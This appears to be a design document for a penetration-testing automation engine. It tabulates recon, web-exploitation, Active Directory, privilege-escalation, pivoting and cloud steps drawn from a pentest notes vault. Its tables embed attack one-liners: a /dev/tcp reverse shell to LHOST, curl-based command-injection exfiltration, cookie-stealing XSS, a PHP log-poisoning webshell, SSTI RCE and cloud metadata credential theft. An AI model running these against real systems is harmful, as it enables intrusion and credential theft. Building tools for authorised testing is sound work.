# DEPENDENCY-MAP — the vault's fact → action graph

> Phase-1 deliverable (§1.3). Every "→ Дальше в зависимости от результата" transition and every
> in-body result-branch extracted from `../Pentest-Vault` (76 notes), normalised into one table:
> **given an observation, what are ALL the relevant next actions, what do they produce, and where
> is it documented.** This is the source of truth the unified engine will encode.
>
> Legend — **tier**: `P` passive (auto) · `A` active (Run) · `X` exploit (Approve).
> `when` uses the proposed fact vocabulary (`GAP-ANALYSIS.md §2`, `RULE-SCHEMA.md §3`); today's
> engine only has the coarse facts, so rows marked ⛔ in the *App?* column cannot fire yet.
> *App?* = ✅ encoded now · 🟡 partial/flattened · ⛔ missing fact or rule.

---

## 0. Reading the params dead-end resolved (the driving symptom)

The live-run symptom — "after `extract-params` the chain dead-ends" — becomes this explicit chain:

```
artifact:urls  ──grep '='──▶  artifact:params
artifact:params ──grep names──▶ artifact:param-names ──arjun validate──▶ param:<name> (live, hidden)
artifact:params ──classify──▶  param.class ∈ {sqli,xss,lfi,ssrf,idor}   (id→sqli, q→xss, file→lfi, url→ssrf, uuid/id→idor)
param.class=sqli  ──sqlmap test──▶ finding:sqli ──sqlmap --dbs/-T --dump[X]──▶ loot:hash ──crack──▶ cred ──reuse──▶ login/SSH/SMB
param.class=xss   ──dalfox──▶      finding:xss  ──cookie/action PoC[X]──▶ session hijack
param.class=lfi   ──ffuf/curl──▶   finding:lfi  ──log-poison / php://filter[X]──▶ RCE / source
param.class=ssrf  ──curl canary──▶ finding:ssrf ──127.0.0.1 / 169.254.169.254[X]──▶ internal / cloud creds
param.class=idor  ──id swap──▶     finding:idor ──seq/ffuf range[X]──▶ PII at scale
```

Today the engine stops at `artifact:param-names` / `var:PARAMURL` because the SQLi/XSS steps live
in the *target-level* file while the param nodes are *node-level*, and no fact carries the param
**class** to route them. Rows 4.x below encode the full fan-out.

---

## 1. Recon (Passive-OSINT, Subdomain-Enum, URL-Harvesting, Web-Fingerprinting, Port-Scanning)

| # | when (observation) | → action(s) | produces | vault note | tier | App? |
|---|---|---|---|---|---|---|
| 1.1 | `var:DOMAIN` set | `dig +short A` | `var:IP` (+scope) | 00-Setup-Variables | P | ✅ |
| 1.2 | `var:DOMAIN` | `dig MX/NS/TXT` | `dns-record` (MX→mail SaaS, TXT→SaaS/SPF, NS→zone) | Passive-OSINT | P | 🟡 (text only) |
| 1.3 | `dns-record:NS` present | `dig AXFR @ns` | zone-transfer dump → many subdomains (finding if works) | 00-Setup-Variables | A | ⛔ |
| 1.4 | `var:DOMAIN` | `subfinder -all` / crt.sh / assetfinder / theHarvester | `asset:subdomain`, `artifact:subs` | Subdomain-Enum, Passive-OSINT | P | ✅ |
| 1.5 | `artifact:subs` | active brute `ffuf/puredns/gobuster dns` | more `asset:subdomain` | Subdomain-Enum | A | ⛔ (no active-brute rule) |
| 1.6 | `artifact:subs` | `httpx -sc -title -td` | `asset` (live) + `web-tech` + `artifact:live` | Subdomain-Enum, httpx | A | 🟡 (tech dropped) |
| 1.7 | server differs by Host header | `ffuf -H "Host: FUZZ.$DOMAIN" -fs` | `asset:vhost` | Subdomain-Enum | A | ⛔ |
| 1.8 | `asset:subdomain` matches `dev/staging/test` | prioritise (debug/default creds) | focus | Subdomain-Enum | P | ⛔ (no tagging) |
| 1.9 | `asset:subdomain` matches `api.` | → API-GraphQL / IDOR / Auth-JWT | route | Subdomain-Enum | A | ⛔ |
| 1.10 | `var:DOMAIN` | `gau --subs` / wayback CDX | `artifact:urls` | URL-Harvesting, gau | P | ✅ |
| 1.11 | `artifact:urls` | `grep '='` | `artifact:params` | URL-Harvesting | P | ✅ |
| 1.12 | `artifact:urls` | `grep -iE '\.(bak\|old\|sql\|env\|zip)'` | `artifact:sensitive` | URL-Harvesting | P | ✅ |
| 1.13 | `artifact:urls` | `grep -iE '/(admin\|api\|upload\|backup)'` | `artifact:interesting` | URL-Harvesting | P | 🟡 |
| 1.14 | `artifact:urls` | `grep '\.js$'` then grep secrets | `artifact:js` → secret/endpoint | URL-Harvesting | P | ⛔ |
| 1.15 | `artifact:params` | classify id/q/file/url/uuid | `param.class` buckets (cand-sqli/xss/lfi/ssrf/idor) | URL-Harvesting | P | ⛔ (no class fact) |
| 1.16 | `artifact:sensitive` has `.sql/.bak/.env` | download, grep secrets | `loot`/finding | URL-Harvesting | P/A | ⛔ |
| 1.17 | `asset` live (web port) | `whatweb -a3` / wafw00f | `web-tech`, `cms`, `waf` | Web-Fingerprinting | A | ⛔ (no parser) |
| 1.18 | `cms=WordPress` | `wpscan --enumerate u,vp,vt` (+hydra xmlrpc) | plugins/users/creds | Web-Fingerprinting | A/X | ⛔ |
| 1.19 | `cms=Joomla/Drupal/Magento/other` | joomscan/droopescan/magescan/CMSeek | CMS vulns | Web-Fingerprinting | A | ⛔ |
| 1.20 | `web-tech`+`version` (any) | `searchsploit <tech ver>` | CVE/exploit lead (finding) | Web-Fingerprinting | P | 🟡 (svc only) |
| 1.21 | `waf` detected | slow down, `--tamper`/encoding, hunt origin IP | evasive strategy | Web-Fingerprinting, wafw00f | A | ⛔ |
| 1.22 | `.git`/`.env`/backup reachable (`curl .git/HEAD`≠404) | download, dump source/secrets | source/secret leak (High) | Web-Fingerprinting, Content-Discovery | X | 🟡 (ffuf flags) |
| 1.23 | missing security headers (CSP/XFO) | note Low; → XSS/clickjacking | Low finding | Web-Fingerprinting | P | ⛔ |

## 2. Scanning / port → service routing (Port-Scanning-Nmap, Methodology/2, masscan, nmap)

| # | when | → action(s) | produces | note | tier | App? |
|---|---|---|---|---|---|---|
| 2.1 | `var:IP` | `nmap -p- --min-rate 5000 -Pn` (masscan for ranges) | `service:open-port` | Port-Scanning, masscan | A | ✅ |
| 2.2 | `service` open (any) | `nmap -p$PORTS -sCV` deep | `service`+`version` (+OS, NSE) | Port-Scanning, nmap | A | ✅ |
| 2.3 | `service.version` known | `searchsploit <svc ver>` / `--nmap xml` | CVE/exploit lead | searchsploit | P | 🟡 |
| 2.4 | `service` = nmap NSE vuln hit (e.g. smb-vuln-ms17-010) | run targeted exploit | known-CVE confirm | nmap NSE | A/X | ⛔ |
| 2.5 | port 21 FTP | check `anonymous:anonymous`, nmap ftp scripts | anon files | Methodology/2 | A | ⛔ |
| 2.6 | port 22 SSH | version→CVE; brute only if users known | version / creds | Methodology/2 | A | ⛔ |
| 2.7 | port 80/443/8080/8443 HTTP | → Web-Fingerprinting → Content-Discovery | web tech+content | Port-Scanning | A | ✅ (ffuf) |
| 2.8 | port 139/445 SMB | → SMB-Enumeration; nmap `smb-os-discovery` | shares/users/OS | Port-Scanning, SMB-Enum | A | 🟡 (netexec step) |
| 2.9 | port 88/389/636/3268 Kerberos/LDAP | → Active-Directory | AD enum | Port-Scanning | A | ⛔ |
| 2.10 | port 3306/5432/1433 DB | try default creds; SQLi if web | DB access | Port-Scanning | A/X | ⛔ |
| 2.11 | port 3389 RDP | brute / creds | remote access | Methodology/2 | X | ⛔ |
| 2.12 | port 25/110/143 mail | VRFY user enum, banners | usernames/version | Methodology/2 | A | ⛔ |
| 2.13 | `service.version` outdated/vuln | → Methodology/3 Exploitation | exploit path | Methodology/2 | X | ⛔ |
| 2.14 | nmap `http-robots.txt` leaks paths | → Content-Discovery | hidden paths | Port-Scanning | A | ⛔ |

## 3. Content discovery & auth surface (Content-Discovery, ffuf, gobuster, nikto, nuclei, arjun)

| # | when | → action(s) | produces | note | tier | App? |
|---|---|---|---|---|---|---|
| 3.1 | `asset` live web | `ffuf -w $DIRLIST -u $URL/FUZZ -mc 200,301,302,401,403 [-recursion -e .php,.bak]` | `artifact:ffuf` + path findings | Content-Discovery, ffuf | A | ✅ |
| 3.2 | `asset` live web | `gobuster dir -x php,txt,bak` / `nikto -h` | paths / stale-version / headers | gobuster, nikto | A | ⛔/⛔ |
| 3.3 | `asset` live web (list) | `nuclei -l -severity critical,high` | `finding` (CVE/exposure/misconfig) | nuclei | A | ✅ |
| 3.4 | always | `curl robots.txt sitemap.xml .git/HEAD .env backup.zip` | leak → finding | Content-Discovery | A | ⛔ (manual) |
| 3.5 | endpoint may take hidden params | `arjun -u $EP -w param-names.txt` | `param:<name>` (hidden) | arjun, Content-Discovery | A | ⛔ |
| 3.6 | found `/admin` `/login` | → Auth-JWT + hydra | auth surface | Content-Discovery | P→A | 🟡 |
| 3.7 | found `/api` id endpoints | → IDOR / API-GraphQL | access-control targets | Content-Discovery | P | ⛔ |
| 3.8 | found input form/param | → SQLi / XSS / CMDi | injection targets | Content-Discovery | P | 🟡 (PARAMURL) |
| 3.9 | found file upload | → File-Upload-LFI | upload surface | Content-Discovery | P | ⛔ |
| 3.10 | found `?url=/?next=/?img=` | → SSRF / LFI | SSRF/LFI target | Content-Discovery | P | ⛔ |
| 3.11 | `403` on a path | access-bypass techniques (method/path/header) | bypass | ffuf, IDOR | A | ⛔ |

## 4. Web vuln classes — the fan-out (SQLi, XSS, IDOR, SSRF, LFI, SSTI, XXE, Auth-JWT, CMDi, API)

| # | when | → action(s) | produces | note | tier | App? |
|---|---|---|---|---|---|---|
| 4.1 | `param.class=sqli` or any query-building input | manual `'`/`OR 1=1`/`SLEEP(5)` then `sqlmap -u/--batch --level 3 --risk 2` | `finding:sqli` + `dbms-type` + subtype | SQL-Injection, sqlmap | A | 🟡 (PARAMURL) |
| 4.2 | `finding:sqli` | `sqlmap --dbs` → `-D db --tables` → `--columns` | DB schema | SQL-Injection | X | ⛔ (no enum step) |
| 4.3 | `finding:sqli` + table found | `sqlmap -T users --dump` | `loot:hash` (creds) | SQL-Injection | X | ✅ (dump step) |
| 4.4 | SQLi high-priv/DBA | `sqlmap --os-shell` / `--file-read` | OS shell / file read | SQL-Injection | X | ⛔ |
| 4.5 | login form + SQLi | `admin'-- -` / `admin' OR '1'='1'-- -` | auth bypass | SQL-Injection | X | ⛔ |
| 4.6 | `loot:hash` | `hashid` → `hashcat -m N $WORDLIST` | `cred` (plaintext) | Password-Cracking | P | ⛔ (no loot table) |
| 4.7 | `cred` obtained | reuse on login / SSH / SMB / WinRM / RDP | lateral access | SQLi, PrivEsc, AD | X | ⛔ |
| 4.8 | SQLi `LOAD_FILE` works | treat as LFI → File-Upload-LFI | file read | SQL-Injection | X | ⛔ |
| 4.9 | `param.class=xss` / reflected input | insert marker then `<script>`; `dalfox url`/`cat\|dalfox pipe` | `finding:xss` | XSS, dalfox | A | 🟡 (PARAMURL) |
| 4.10 | `finding:xss` + cookie not HttpOnly | cookie-exfil PoC (`Image().src=…+document.cookie`) | session hijack | XSS | X | ⛔ |
| 4.11 | `finding:xss` + HttpOnly | actions-as-victim / phishing / keylog | account actions | XSS | X | ⛔ |
| 4.12 | request has `id/user_id/uuid/order/invoice` | `curl …/1001` then `/1002` compare | `finding:idor` | IDOR | A | ⛔ |
| 4.13 | `finding:idor` | `for i in seq…` / `ffuf -w <(seq) -mc 200 -fr denied` | breach scale (PII of N) | IDOR | X | ⛔ |
| 4.14 | access control present | method swap, `/%2e/admin`, `X-Original-URL`, `X-Forwarded-For:127.0.0.1` | bypass | IDOR | A | ⛔ |
| 4.15 | form `{name,email}` | add `{"isAdmin":true}`/`{"role":"admin"}` (mass assignment) | privesc | IDOR, API | X | ⛔ |
| 4.16 | `param.class=ssrf` (`?url=/?img=/?next=/?webhook=`) | `curl "?url=http://LHOST/ping"` + canary listener | `finding:ssrf` | SSRF | A | ⛔ |
| 4.17 | `finding:ssrf` | `?url=http://127.0.0.1:8080/`, `http://localhost/admin` | internal service | SSRF | X | ⛔ |
| 4.18 | `finding:ssrf` reaches cloud | `?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>` | `cloud-cred` (AWS) | SSRF, Cloud | X | ⛔ |
| 4.19 | SSRF filters block 127.0.0.1 | `127.1`, `2130706433`, `[::1]`, `localtest.me`, redirect | filter bypass | SSRF | A | ⛔ |
| 4.20 | SSRF `file://` works / `gopher://` | `file:///etc/passwd` (→LFI) / gopher→Redis/DB RCE | file read / RCE | SSRF | X | ⛔ |
| 4.21 | `param.class=lfi` (`?page=/?file=/?include=`) | `?file=/etc/passwd`, `../`, `%00`, `php://filter…base64` | `finding:lfi` + source/creds | File-Upload-LFI | A | ⛔ |
| 4.22 | `finding:lfi` + writable log | log-poison `User-Agent:<?php system($_GET[c])?>` then include log | LFI→RCE | File-Upload-LFI | X | ⛔ |
| 4.23 | `allow_url_include`/RFI | `data://`, `php://input`, `http://LHOST/shell.txt` | direct RCE | File-Upload-LFI | X | ⛔ |
| 4.24 | file upload form | `shell.php` + bypass (`.php.jpg`,`.phtml`,`Content-Type`,`GIF89a`) | webshell placed | File-Upload-LFI | X | ⛔ |
| 4.25 | webshell path known | `curl uploads/shell.php?c=<revshell>` + `nc -lvnp` | reverse shell | File-Upload-LFI | X | ⛔ |
| 4.26 | input reflected where "computed" | probe `${7*7}`/`{{7*7}}`/`#{7*7}`/`<%=7*7%>` | `finding:ssti` + engine | SSTI | A | ⛔ |
| 4.27 | `finding:ssti` Jinja2/etc | `{{cycler.__init__.__globals__.os.popen('id').read()}}`; `tplmap --os-shell` | RCE | SSTI | X | ⛔ |
| 4.28 | SSTI read-only | `{{config}}`→`SECRET_KEY`→forge session | forged token → Auth-JWT | SSTI | X | ⛔ |
| 4.29 | endpoint accepts XML | inject `<!ENTITY test "x">`&test; | `finding:xxe` | XXE | A | ⛔ |
| 4.30 | `finding:xxe` | `<!ENTITY xxe SYSTEM "file:///etc/passwd">`; blind OOB `evil.dtd` | file read / exfil | XXE | X | ⛔ |
| 4.31 | XXE can hit URLs | `SYSTEM "http://169.254.169.254/…"` → SSRF | cloud metadata / internal | XXE | X | ⛔ |
| 4.32 | login exists | defaults `admin:admin` then `hydra … http-post-form` (check lockout) | `cred` | Auth-JWT, hydra | A | ⛔ |
| 4.33 | login/register/reset differ per user | user enumeration (msg/timing diff) | `username-list` | Auth-JWT | A | ⛔ |
| 4.34 | password reset weak | predictable token / Host-header injection | account takeover | Auth-JWT | X | ⛔ |
| 4.35 | `jwt-token` present | decode; test `alg:none`; `hashcat -m 16500`; RS256→HS256; `jwt_tool` | JWT weakness | Auth-JWT | A | ⛔ |
| 4.36 | JWT secret cracked/weak alg | re-sign `{"role":"admin"}` (`jwt_tool -S hs256 -p`) | forged admin token | Auth-JWT | X | ⛔ |
| 4.37 | logged in as user | → IDOR (reach others' objects) | lateral/vertical | Auth-JWT | X | ⛔ |
| 4.38 | logged in as admin | → File-Upload upload→RCE / management | RCE | Auth-JWT | X | ⛔ |
| 4.39 | `param:?host=/?ip=/?cmd=` | inject `; id`, `&& id`, `\| id`, `$(id)`, `%0aid` | `finding:cmdi` (RCE) | Command-Injection | A | ⛔ |
| 4.40 | CMDi no output | blind `&& sleep 5` / `&& curl LHOST/$(whoami)` | blind RCE / exfil | Command-Injection | X | ⛔ |
| 4.41 | `finding:cmdi` | `;bash -c 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1'` + `nc` | reverse shell | Command-Injection | X | ⛔ |
| 4.42 | `api.`/`/api/`/`/graphql` found | `curl swagger.json\|jq`, `/openapi.json`; `ffuf api-endpoints.txt` | API endpoints/schema | API-GraphQL | A | ⛔ |
| 4.43 | REST endpoint w/ id | IDOR curl; drop token; `-X PUT {"role":"admin"}` | IDOR/broken-auth/mass-assign | API-GraphQL | X | ⛔ |
| 4.44 | `/graphql` | introspection `{__schema{types{name fields{name}}}}`; `graphw00f` | full schema | API-GraphQL | A | ⛔ |
| 4.45 | GraphQL schema known | query `{users{email passwordHash}}`; mutation `updateUser(role:"admin")` | data exfil / mutation | API-GraphQL | X | ⛔ |

## 5. Network / AD / post-exploitation / pivot / cloud

| # | when | → action(s) | produces | note | tier | App? |
|---|---|---|---|---|---|---|
| 5.1 | port 139/445 | `enum4linux-ng -A`; `nmap smb-os-discovery,smb-security-mode` | OS/signing/domain/users/shares | SMB-Enum | A | ⛔ |
| 5.2 | null session allowed | `smbclient -L //IP -N`; `netexec smb -u '' -p '' --shares` | anon shares/users | SMB-Enum | A | 🟡 (smb-enum step) |
| 5.3 | share READ/WRITE non-standard | `smbclient //IP/Share -N`, `mget *` | share contents / upload | SMB-Enum | A | ⛔ |
| 5.4 | `smb-signing=false` | SMB relay viable | relay vector | SMB-Enum | X | ⛔ |
| 5.5 | `username-list` | save `users.txt` | spray/roast input | SMB-Enum, AD | A | ⛔ |
| 5.6 | `cred` + WinRM | `netexec winrm` → `evil-winrm` | shell | SMB-Enum | X | ⛔ |
| 5.7 | ms17-010 vulnerable | EternalBlue | SYSTEM | SMB-Enum | X | ⛔ |
| 5.8 | any domain `cred` | `bloodhound-python -c All`; `netexec ldap --users --groups`; ldapsearch | domain graph / path-to-DA | AD | A | ⛔ |
| 5.9 | `username-list`, no creds | `impacket-GetNPUsers -no-pass` (AS-REP) → `hashcat -m 18200` | cracked password | AD | X | ⛔ |
| 5.10 | SPN accounts + creds | `impacket-GetUserSPNs -request` → `hashcat -m 13100` | service password | AD | X | ⛔ |
| 5.11 | `cred`/NTLM hash | `evil-winrm`; `netexec -H <hash>` (PtH); `impacket-psexec/wmiexec` | shell | AD | X | ⛔ |
| 5.12 | admin on host/domain | `impacket-secretsdump`; mimikatz lsass | local secrets / hashes | AD, Win-PrivEsc | X | ⛔ |
| 5.13 | Domain Admin | `secretsdump -just-dc` (DCSync) | all hashes incl krbtgt | AD | X | ⛔ |
| 5.14 | krbtgt hash | forge Golden Ticket | permanent domain control (Critical) | AD | X | ⛔ |
| 5.15 | `shell` obtained (raw) | stabilise TTY (`python pty` / `script` / socat) | usable shell | Shell-Upgrade | X | ⛔ |
| 5.16 | shell, `os=linux`, low-priv | `sudo -l`; run linpeas | privesc leads | Linux-PrivEsc | X | ⛔ |
| 5.17 | `sudo -l` binary / SUID / capability | GTFOBins escape | root | Linux-PrivEsc | X | ⛔ |
| 5.18 | writable cron / passwd / docker-lxd / NFS no_root_squash | inject / escape | root | Linux-PrivEsc | X | ⛔ |
| 5.19 | shell, `os=windows`, low-priv | winPEAS/PowerUp; `whoami /priv` | privesc leads | Win-PrivEsc | X | ⛔ |
| 5.20 | `SeImpersonate`/`SeAssignPrimaryToken` | PrintSpoofer/GodPotato/JuicyPotatoNG | SYSTEM | Win-PrivEsc | X | ⛔ |
| 5.21 | `SeBackup`/`SeDebug` | read SAM/SYSTEM / dump lsass | hashes | Win-PrivEsc | X | ⛔ |
| 5.22 | unquoted service path / AlwaysInstallElevated | service hijack / evil.msi | SYSTEM | Win-PrivEsc | X | ⛔ |
| 5.23 | root/SYSTEM | loot (/root, shadow, keys); `secretsdump`; find hosts | loot / PtH / pivot targets | Linux/Win-PrivEsc | X | ⛔ |
| 5.24 | host is domain-joined | → Active-Directory from new context | domain escalation | Win-PrivEsc | X | ⛔ |
| 5.25 | foothold sees internal subnet | `ip a`/route; ping-sweep /24 | internal hosts | Pivoting | X | ⛔ |
| 5.26 | foothold has SSH | `ssh -L/-D/-R` | tunnel/SOCKS | Pivoting | X | ⛔ |
| 5.27 | foothold no SSH | chisel `server --reverse`/`client R:socks`; ligolo-ng | tunnel | Pivoting | X | ⛔ |
| 5.28 | tunnel up | `proxychains nmap -sT`; proxychains any tool | internal scan/attack | Pivoting | A/X | ⛔ |
| 5.29 | SSRF/leak/host-file → IMDS or `~/.aws/credentials` | harvest | `cloud-cred` (AWS) | Cloud | P/X | ⛔ |
| 5.30 | `cloud-cred` | `aws sts get-caller-identity` | identity/role | Cloud | A | ⛔ |
| 5.31 | AWS identity/role | `aws iam list-attached-role-policies`, `s3 ls`, `secretsmanager list-secrets`, `ssm describe-parameters` | perms + resources | Cloud | A | ⛔ |
| 5.32 | suspected open S3 | `aws s3 ls s3://b --no-sign-request`; `curl b.s3.amazonaws.com` | anon bucket contents | Cloud | A | ⛔ |
| 5.33 | IAM privesc perms (`iam:PutUserPolicy`,`CreateAccessKey`,`sts:AssumeRole`) | escalate (pacu / hackingthe.cloud) | higher AWS privilege | Cloud | X | ⛔ |
| 5.34 | want automated cloud enum | `pacu`, `scout aws`, `enumerate-iam` | misconfigs / privesc paths | Cloud | A | ⛔ |

## 6. Reporting & knowledge-DB lookups

| # | when | → action(s) | produces | note | tier | App? |
|---|---|---|---|---|---|---|
| 6.1 | any `finding` | fill `Vulnerability-Template`, link `Target-Template` | report entry | Methodology/5 | P | 🟡 (findings drawer) |
| 6.2 | `service`+`version` (**KB: Exploit-DB**) | `searchsploit <ver>` / `--nmap xml`; `-x` read; `-m` mirror | exploit leads → weaponise | searchsploit | P→X | ✅ (search) |
| 6.3 | live host (**KB: nuclei templates**) | `nuclei -l -tags cve,exposure` | template hits (finding) | nuclei | A | ✅ |
| 6.4 | `service`+`product` (**KB: default-creds**) | look up known defaults, try before brute | candidate `cred` | hydra, netexec, nmap NSE, nikto | A | ⛔ (new KB) |
| 6.5 | `service.version` / `cms.version` (**KB: CVE→exploit**) | map version→CVE id→PoC | `cve` + exploit lead | Methodology, Web-Fingerprinting | P→X | ⛔ (needs `cve` fact) |
| 6.6 | `loot:hash` (**KB: hash-format**) | `hashid` → `hashcat -m` mode | crack mode → `cred` | Password-Cracking | P | ⛔ |

---

## 7. Structural observations feeding RULE-SCHEMA

1. **The graph is dominated by `X` (exploit) transitions past first-contact.** Recon/scan is a
   thin passive/active funnel; the depth is in web-vuln and post-exploitation, almost all gated
   behind Approve. The tier model already fits — nothing needs to auto-fire deep.
2. **Routing needs a `param.class` / `finding.class` fact.** The single biggest missing primitive:
   most rows in §4 fire on *which class* of injectable/finding we have, not on a generic
   "finding exists." Rows 1.15 + 4.* are unreachable without it.
3. **"KB-lookup" is a recurring shape** (rows 6.2–6.6): `known-artifact-in → static-DB match →
   ranked leads-out → verify`. Exploit-DB and nuclei already exist; default-creds and CVE→exploit
   are the same shape and were approved for modelling. Generalise into one rule kind.
4. **Loot/credential reuse is a cross-cutting edge** (4.6→4.7, 5.11, 5.23): a `cred`/`hash` fact
   produced anywhere should light up reuse actions on *every* auth surface. This is inherently a
   fact-store rule (engagement scope), not a node-local one — argues for the merge.
5. **Many transitions are "route to note X"** (e.g. 1.9, 3.6–3.10). These are cheap to encode as
   passive "co-pilot" rules that surface the relevant vault technique without running anything —
   they make the frontier *comprehensive* even where automation isn't wired.
